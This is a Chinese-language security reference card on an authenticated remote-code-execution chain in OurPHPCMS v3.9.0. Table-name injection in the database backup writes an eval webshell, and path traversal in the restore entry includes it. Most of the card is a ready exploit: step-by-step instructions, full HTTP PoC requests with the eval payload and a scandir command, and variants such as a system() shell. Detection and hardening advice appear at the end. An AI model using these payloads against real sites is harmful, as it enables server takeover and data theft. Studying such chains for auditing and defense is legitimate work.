---
id: web-php-file-inclusion-ourphpcms-backup-write-version-bypass
title: OurPHPCMS 数据库备份写 PHP + 恢复入口路径穿越包含：fsqltable 表名注入写 eval 马，借 VERSION 常量绕过守卫 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: ourphpcms-backup-write-table-name-injection-include-getshell
aliases:
- OurPHPCMS 备份getshell
- ourphp_bakgo 写文件
- fsqltable 表名注入
- 数据库备份写webshell
- VERSION 常量绕过
- index_pg loadpage 路径穿越
tags:
- php
- file-inclusion
- arbitrary-file-write
- database-backup
- cms
- source-audit
- getshell
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
affected_versions: v3.9.0 (20211202)
verification:
  verified_by: verifier-V716
  verified_at: '2026-11-14T01:38:38+08:00'
  notes: 已对照原文及图 50-61/远程图核对：writefile 落盘路径、fsqltable 表名注入写 eval、VERSION 守卫与 loadpage 穿越、奇偶次限制均一致；未本机复跑。
---

## 一句话结论

OurPHPCMS 后台数据库备份 `/client/manage/ourphp_bakgo.php` 的 `writefile()` 把 `$_POST['dir']`、`filename`、`page` 直接拼成路径写 `.php` 文件，写入内容来自 `sqldumptable()` 对 `$_POST['fsqltable']` **键名（表名）** 的拼接 `create("$table","$sql");`；把表名键构造成 `` ourphp_ad`#","(Id_P int)");eval($_POST{cmd});# `` 即可在备份文件里写出一句 `eval`。写入文件开头的 `if(!defined('VERSION')) exit` 守卫，则借助备份恢复入口 `/function/backup/<时间>/index.php`——它先 `define("VERSION","1.1")` 再 `include("index_pg$_POST[loadpage].php")`，用 `loadpage=/../../<备份目录>/_pg1` 路径穿越包含刚写的马，最终在后台管理员权限下执行任意 PHP 代码。

## 原理

- **任意路径写 PHP**：`writefile($data,$method='w')` 中 `$file = "{$_POST[filename]}_pg{$_POST[page]}.php"; $fp=fopen("$_POST[dir]/$file","$method"); flock($fp,2); fwrite($fp,$data);`——目录、文件名、页码全部来自 POST，扩展名固定 `.php`，等于一个任意目录 PHP 文件写入原语。`dealdata()` 按 `$_POST['filesize']` 分页，把累积的 dump 字符串加上 `\r\n?>` 后调用 `writefile`。
- **表名进入 dump 内容**：`sqldumptable($table,...)` 里 `$query = $db->create("SHOW CREATE TABLE `$table`",2);` 取建表语句，随后 `$dumpstring = "create(\"$table\",\"$sql\");\r\n\r\n";`。`$table` 来自 `$tablearr[] = key($_POST['fsqltable'])`，完全可控。构造表名让 `SHOW CREATE TABLE \`ourphp_ad\`#` 正常返回 `ourphp_ad` 的建表语句，而 `$dumpstring` 被拼成：
  `create("ourphp_ad`#","(Id_P int)");eval($_POST{cmd});#","...");`
  `#` 注释掉后面的干扰字符，`eval($_POST{cmd})` 成为文件里可执行的 PHP。
- **VERSION 守卫与为何需要包含**：写出的 `_pg1.php` 第一行是 `if(!defined('VERSION')){echo "<meta ...>";exit;}`，直接访问会因常量未定义而退出。备份恢复入口 `index.php` 在文件开头 `define("VERSION","1.1");`，然后 `include("index_pg$_POST[loadpage].php");`；`loadpage` 可控，传入 `/../../<备份目录>/_pg1` 后实际路径为 `index_pg/../../<备份目录>/_pg1.php`，`index_pg` 被 `..` 抵消，穿越到备份目录里的 webshell。因为 include 发生在 VERSION 定义之后，守卫被绕过。
- **为什么能写进正常备份流程**：备份页支持导出格式 `.php`（用于在新服务器恢复），这是设计功能；问题在于表名/dir/filename 未过滤且被拼进文件内容。攻击者只需在正常备份请求中把 `fsqltable` 的键替换为恶意表名、把 `dir` 指向一个不存在的备份目录（避免「目录已有文件」的检查），即可让正常备份逻辑替自己写马。
- **`create()`/`query()` 的 exit 约束**：恢复入口的 `query($sql)` 在 `$db->create($sql,2)` 失败时 `exit`，会中断 eval。为让 `CREATE TABLE \`ourphp_ad\` (Id_P int)` 成功，传入非空 `db_temptable=ourphp_ad`（避免生成随机临时表）与非空 `db_safttemptable`（跳过 DROP）；第一次访问建表成功并执行 eval，第二次访问因表已存在报错触发 exit，所以文中出现「奇数次可用、偶数次不可用」，实践上可先用该马再写一个独立 webshell。
- **导入密码**：恢复入口用 `md5($_POST['db_pass'])` 与备份时设置的导入密码比对；攻击者在创建备份时自己设置 `back_pass`（文中为 1），后续请求带 `db_pass=1` 即通过。

## 触发条件

- 攻击者拥有 OurPHPCMS 后台管理员权限（后台备份/恢复功能）。
- 数据库连接正常，`ourphp_bakgo.php` 可访问；备份目录可写（`is_dir`/`mkdir`/`chmod 0777` 逻辑会自动创建）。
- 备份恢复入口 `/function/backup/<时间>/index.php` 可 Web 访问（Apache/PHP，文中为 PHP 5.6.9 + MySQL 5.7.26）。
- 攻击者知道或自行设置备份导入密码。

## 利用步骤

1. 正常进入后台「数据库备份」页，选择一张表，设置「存放目录」为 `../../function/backup/<新目录名>`（文末追加随机数字避免目录已存在检查）、生成格式 `.php`、设置导入密码（如 1），提交备份并抓包。
2. 把 `fsqltable` 的键改为恶意表名（URL 编码）：
   ``fsqltable%5Bourphp_ad`%23","(Id_P int)");eval($_POST{cmd});%23%5D=2272,224``
   同时保持 `action=databackup&back_type=partsave&dir=../../function/backup/202301151194&page=1` 等正常字段；服务器会在该目录写出 `_pg1.php`（文件名由 `filename` 控制，文中为空/`index`）。页面提示备份完成。
3. 先做一次正常备份，得到备份恢复入口 `index.php`（含 `define("VERSION","1.1")` 与 `include("index_pg$_POST[loadpage].php")`），并记下其路径 `/function/backup/2023011522/index.php`。
4. 访问该入口，输入导入密码，抓包后改为：
   `db_pass=1&nextpgtimeout=2&db_safttemptable=1&action=导入&loadpage=/../../202301151194/_pg1&cmd=print_r(scandir("../../"));&db_temptable=ourphp_ad`
   发送后 `index.php` 先定义 VERSION，再 include `_pg1.php`，`create("ourphp_ad","(Id_P int)")` 建表成功不触发 exit，`eval($_POST{cmd})` 执行，返回目录列表即成功。
5. 用该马写一个独立 webshell（避免奇偶页限制），或在第二次访问前 DROP `ourphp_ad` 表再重试。
6. 清理：删除备份目录与写入的 PHP 文件，检查 Web 日志。

## PoC

```http
POST /client/manage/ourphp_bakgo.php?&framename=main HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin-session>

faisunsql_postvars=<备份口令自动生成值>&fsqltable%5Bourphp_ad`%23","(Id_P int)");eval($_POST{cmd});%23%5D=2272%2C224&tabledumping=0&action=databackup&back_type=partsave&dosubmit=%E4%B8%8B%E4%B8%80%E6%AD%A5&dir=../../function/backup/202301151194&page=1
```

```http
POST /function/backup/2023011522/index.php?&framename=main HTTP/1.1
Host: 127.0.0.1
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<admin-session>

db_pass=1&nextpgtimeout=2&db_safttemptable=1&action=%E5%AF%BC%E5%85%A5&loadpage=/../../202301151194/_pg1&cmd=print_r(scandir("../../"));&db_temptable=ourphp_ad
```

说明：payload 与文中最终数据包一致；文中调试确认写入内容为 `<?php if(!defined('VERSION')){...exit;} create("ourphp_ad`","(Id_P int)");eval($_POST{cmd});#...` 且包含调用返回目录数组。未在本机复跑。

## 变体与关联

- [[web-php-rce-empirebak-backup-tablename-config-injection]]、[[web-php-rce-ibos-database-backup-filename-command-injection]]：同为「数据库备份功能写文件」家族，但分别是配置注入与文件名命令注入；本卡是备份 dump 内容中的表名注入 + 恢复入口 include 组合。
- [[web-php-file-inclusion-theme-preview-tpl-rce-root-cron]]：后台模板/预览类文件包含 getshell，可作为对照。
- 变体：`$_POST['dir']` 也可直接写到 Web 根（如 `../../`）逃避备份目录；`filename`/`page` 可控制最终文件名；不依赖 `eval` 时，可把 `$dumpstring` 改为写入 `<?php system($_POST[cmd]);?>` 形式（取决于拼接位置与注释）。
- 边界：需要后台权限；`SHOW CREATE TABLE` 的表名需真实存在（用 `#` 注释剩余部分）；恢复入口的 `query()` 失败会 exit，必须保证 `CREATE TABLE` 成功；备份目录不可访问/不可写时失效。

## 检测与防御

- 检测：`ourphp_bakgo.php` 请求中 `fsqltable` 键含反引号、`#`、引号、`eval(`、`$_POST` 等；`dir` 含 `../` 且指向 `function/backup` 之外的路径。
- 检测：备份目录中出现内容含 `eval($_POST`、`create("`、`VERSION` 的 PHP 文件；随后 `/function/backup/*/index.php` 的 `loadpage` 含 `../` 路径穿越。
- 防御：`writefile()` 的 `dir` 固定到白名单备份根目录，`filename` 只允许 `[A-Za-z0-9_-]`；`fsqltable` 键必须校验为真实表名（`SHOW TABLES` 比对）；恢复入口 `loadpage` 只允许纯数字并用 `basename` 限制前缀；禁止备份目录 Web 可执行（`.htaccess` 禁止 PHP）。
- 响应：删除恶意备份文件、排查同期后台账号与会话、检查是否已写独立 webshell，轮换数据库/后台凭据。
